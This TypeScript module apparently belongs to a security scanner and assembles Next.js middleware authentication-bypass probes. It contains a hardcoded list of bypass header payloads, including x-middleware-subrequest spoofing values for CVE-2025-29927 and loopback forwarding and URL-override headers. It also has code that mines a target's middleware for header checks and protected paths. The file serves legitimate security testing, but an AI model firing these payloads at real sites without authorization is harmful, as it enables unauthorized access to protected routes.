import { isIdent, isPunct, tokenize, type Token } from '../../discovery/js-tokenizer.js';

export interface BypassHeaderCandidate {
  readonly name: string;
  readonly value: string;
  readonly source: 'static' | 'wordlist';
}

/**
 * Standard real-world proxy/middleware bypass headers (CVE-2025-29927 subrequest
 * spoofing, trusted loopback forwarding, and reverse-proxy URL override headers).
 */
export const STANDARD_BYPASS_HEADERS: readonly BypassHeaderCandidate[] = [
  { name: 'x-middleware-subrequest', value: 'middleware', source: 'wordlist' },
  {
    name: 'x-middleware-subrequest',
    value: 'middleware:middleware:middleware:middleware:middleware',
    source: 'wordlist',
  },
  {
    name: 'x-middleware-subrequest',
    value: 'src/middleware:src/middleware:src/middleware:src/middleware:src/middleware',
    source: 'wordlist',
  },
  { name: 'x-forwarded-for', value: '127.0.0.1', source: 'wordlist' },
  { name: 'x-original-url', value: '/', source: 'wordlist' },
  { name: 'x-rewrite-url', value: '/', source: 'wordlist' },
];

const RFC_HEADER_NAME_RE = /^[!#$%&'*+\-.^_`|~0-9A-Za-z]+$/;

const NON_BYPASS_STANDARD_HEADERS = new Set([
  'accept',
  'accept-encoding',
  'accept-language',
  'cache-control',
  'connection',
  'content-length',
  'content-type',
  'cookie',
  'host',
  'if-modified-since',
  'if-none-match',
  'origin',
  'pragma',
  'range',
  'referer',
  'sec-fetch-dest',
  'sec-fetch-mode',
  'sec-fetch-site',
  'te',
  'transfer-encoding',
  'upgrade',
  'user-agent',
]);

function unquoteString(token: Token | undefined): string | undefined {
  if (token?.kind !== 'string' || token.value.length < 2) {
    return undefined;
  }
  const quote = token.value.charAt(0);
  if (token.value.charAt(token.value.length - 1) !== quote) {
    return undefined;
  }
  return token.value.slice(1, -1);
}

function isEqualityOp(tokens: readonly Token[], index: number): number {
  if (isPunct(tokens[index], '=') && isPunct(tokens[index + 1], '=')) {
    return isPunct(tokens[index + 2], '=') ? 3 : 2;
  }
  return 0;
}

/**
 * Peeks ahead after `headers.get('...')` or `headers['...']` (including simple chaining
 * like `?.toLowerCase()` or `?.trim()`) to extract an explicitly compared string literal.
 */
function findComparedValueAfter(tokens: readonly Token[], afterExprIndex: number): string | undefined {
  let cursor = afterExprIndex;

  while (cursor < tokens.length) {
    if (isPunct(tokens[cursor], '?') && isPunct(tokens[cursor + 1], '.')) {
      cursor += 2;
    } else if (isPunct(tokens[cursor], '.')) {
      cursor += 1;
    } else {
      break;
    }

    if (
      tokens[cursor]?.kind === 'identifier' &&
      isPunct(tokens[cursor + 1], '(') &&
      isPunct(tokens[cursor + 2], ')')
    ) {
      cursor += 3;
      continue;
    }
    break;
  }

  const eqLen = isEqualityOp(tokens, cursor);
  if (eqLen > 0) {
    return unquoteString(tokens[cursor + eqLen]);
  }
  return undefined;
}

/** Peeks before a `headers` expression for Yoda comparisons like `'true' === req.headers.get(...)`. */
function findComparedValueBefore(tokens: readonly Token[], headersIndex: number): string | undefined {
  let start = headersIndex;
  while (start >= 2) {
    if (isPunct(tokens[start - 1], '.') && tokens[start - 2]?.kind === 'identifier') {
      start -= 2;
      continue;
    }
    if (
      start >= 3 &&
      isPunct(tokens[start - 1], '.') &&
      isPunct(tokens[start - 2], '?') &&
      tokens[start - 3]?.kind === 'identifier'
    ) {
      start -= 3;
      continue;
    }
    break;
  }

  if (start >= 4 && isPunct(tokens[start - 1], '=') && isPunct(tokens[start - 2], '=')) {
    const eqStart = isPunct(tokens[start - 3], '=') ? start - 3 : start - 2;
    return unquoteString(tokens[eqStart - 1]);
  }
  return undefined;
}

function isUsableCustomHeaderName(rawName: string): boolean {
  const lower = rawName.trim().toLowerCase();
  if (lower.length === 0 || !RFC_HEADER_NAME_RE.test(lower)) {
    return false;
  }
  return !NON_BYPASS_STANDARD_HEADERS.has(lower);
}

/**
 * Statically extracts custom request header names (and any compared string literal values)
 * checked via `headers.get(...)`, `headers.has(...)`, or `headers[...]` in a Next.js
 * proxy/middleware file. Comments and string bodies are tokenized safely.
 */
export function extractProxyHeaderCandidates(source: string): readonly BypassHeaderCandidate[] {
  const tokens = tokenize(source);
  const extracted: BypassHeaderCandidate[] = [];
  const seen = new Set<string>();
  const headerAliases = new Set<string>(['headers']);

  // Track simple local aliases like `const hdrs = request.headers;` or `const hdrs = await headers();`.
  for (let i = 0; i + 3 < tokens.length; i += 1) {
    if (
      (isIdent(tokens[i], 'const') || isIdent(tokens[i], 'let') || isIdent(tokens[i], 'var')) &&
      tokens[i + 1]?.kind === 'identifier' &&
      isPunct(tokens[i + 2], '=')
    ) {
      const aliasName = tokens[i + 1]?.value;
      if (aliasName === undefined) {
        continue;
      }
      let rhs = i + 3;
      if (isIdent(tokens[rhs], 'await')) {
        rhs += 1;
      }
      if (
        (isIdent(tokens[rhs], 'headers') && isPunct(tokens[rhs + 1], '(') && isPunct(tokens[rhs + 2], ')')) ||
        (tokens[rhs]?.kind === 'identifier' &&
          isPunct(tokens[rhs + 1], '.') &&
          isIdent(tokens[rhs + 2], 'headers') &&
          !isPunct(tokens[rhs + 3], '.') &&
          !isPunct(tokens[rhs + 3], '['))
      ) {
        headerAliases.add(aliasName);
      }
    }
  }

  const addCandidate = (rawName: string, value: string): void => {
    if (!isUsableCustomHeaderName(rawName)) {
      return;
    }
    const name = rawName.trim().toLowerCase();
    const key = `${name}\u0000${value}`;
    if (!seen.has(key)) {
      seen.add(key);
      extracted.push({ name, value, source: 'static' });
    }
  };

  for (let i = 0; i < tokens.length; i += 1) {
    const token = tokens[i];
    if (token?.kind !== 'identifier' || !headerAliases.has(token.value)) {
      continue;
    }

    let cursor = i + 1;
    // Handle `headers().get(...)` and `(await headers()).get(...)` as well as `req.headers.get(...)`.
    if (isPunct(tokens[cursor], '(') && isPunct(tokens[cursor + 1], ')')) {
      cursor += 2;
      if (isPunct(tokens[cursor], ')')) {
        cursor += 1;
      }
    }

    // Optional chaining before `.get` / `.has` / `[...]`
    if (isPunct(tokens[cursor], '?') && isPunct(tokens[cursor + 1], '.')) {
      cursor += 2;
    } else if (isPunct(tokens[cursor], '.')) {
      cursor += 1;
    } else if (!isPunct(tokens[cursor], '[')) {
      continue;
    }

    let rawHeaderName: string | undefined;
    let afterExprIndex = -1;

    if (
      (isIdent(tokens[cursor], 'get') || isIdent(tokens[cursor], 'has')) &&
      isPunct(tokens[cursor + 1], '(')
    ) {
      rawHeaderName = unquoteString(tokens[cursor + 2]);
      if (rawHeaderName !== undefined && isPunct(tokens[cursor + 3], ')')) {
        afterExprIndex = cursor + 4;
      }
    } else if (isPunct(tokens[cursor], '[')) {
      rawHeaderName = unquoteString(tokens[cursor + 1]);
      if (rawHeaderName !== undefined && isPunct(tokens[cursor + 2], ']')) {
        afterExprIndex = cursor + 3;
      }
    }

    if (rawHeaderName === undefined || afterExprIndex < 0) {
      continue;
    }

    const comparedValue =
      findComparedValueAfter(tokens, afterExprIndex) ?? findComparedValueBefore(tokens, i);
    if (comparedValue !== undefined && comparedValue.length > 0 && !/[\r\n\0]/.test(comparedValue)) {
      addCandidate(rawHeaderName, comparedValue);
    } else {
      addCandidate(rawHeaderName, 'true');
      addCandidate(rawHeaderName, '1');
    }
  }

  return extracted;
}

/**
 * Extracts concrete probeable path prefixes from `export const config = { matcher: ... }`
 * in a proxy/middleware file so protected routes not present in static page lists can still
 * be probed for bypasses.
 */
export function extractProxyMatcherPaths(source: string): readonly string[] {
  const tokens = tokenize(source);
  const paths: string[] = [];
  const seen = new Set<string>();

  const addPattern = (rawPattern: string): void => {
    if (!rawPattern.startsWith('/')) {
      return;
    }
    // Skip complex regex negative-lookahead matchers like `/((?!api|_next).*)`.
    if (rawPattern.includes('(') || rawPattern.includes('?')) {
      return;
    }
    const base = rawPattern
      .replace(/\/:[A-Za-z0-9_]+[*+?]?/g, '')
      .replace(/\/{2,}/g, '/');
    const normalized = base === '' ? '/' : base.length > 1 && base.endsWith('/') ? base.slice(0, -1) : base;
    if (normalized !== '/' && !seen.has(normalized)) {
      seen.add(normalized);
      paths.push(normalized);
    }
  };

  for (let i = 0; i < tokens.length; i += 1) {
    if (!isIdent(tokens[i], 'matcher') || !isPunct(tokens[i + 1], ':')) {
      continue;
    }

    const first = tokens[i + 2];
    const single = unquoteString(first);
    if (single !== undefined) {
      addPattern(single);
      continue;
    }

    if (isPunct(first, '[')) {
      let depth = 1;
      for (let k = i + 3; k < tokens.length && depth > 0; k += 1) {
        const token = tokens[k];
        if (isPunct(token, '[') || isPunct(token, '{')) {
          depth += 1;
        } else if (isPunct(token, ']') || isPunct(token, '}')) {
          depth -= 1;
        } else if (token?.kind === 'string') {
          const prev = tokens[k - 1];
          // Support both string elements `['/admin/:path*']` and `{ source: '/admin/:path*' }`
          if (!isPunct(prev, ':') || isIdent(tokens[k - 2], 'source')) {
            const value = unquoteString(token);
            if (value !== undefined) {
              addPattern(value);
            }
          }
        }
      }
    }
  }

  return paths;
}

/**
 * Combines statically extracted custom headers from `proxyFile` with the standard
 * real-world bypass wordlist, deduplicated by `(headerName, value)`.
 */
export function buildBypassHeaderList(
  proxySource: string | undefined,
): readonly BypassHeaderCandidate[] {
  const combined: BypassHeaderCandidate[] = [];
  const seen = new Set<string>();

  const pushUnique = (candidate: BypassHeaderCandidate): void => {
    const key = `${candidate.name.toLowerCase()}\u0000${candidate.value}`;
    if (!seen.has(key)) {
      seen.add(key);
      combined.push(candidate);
    }
  };

  if (proxySource !== undefined) {
    for (const candidate of extractProxyHeaderCandidates(proxySource)) {
      pushUnique(candidate);
    }
  }

  for (const candidate of STANDARD_BYPASS_HEADERS) {
    pushUnique(candidate);
  }

  return combined;
}
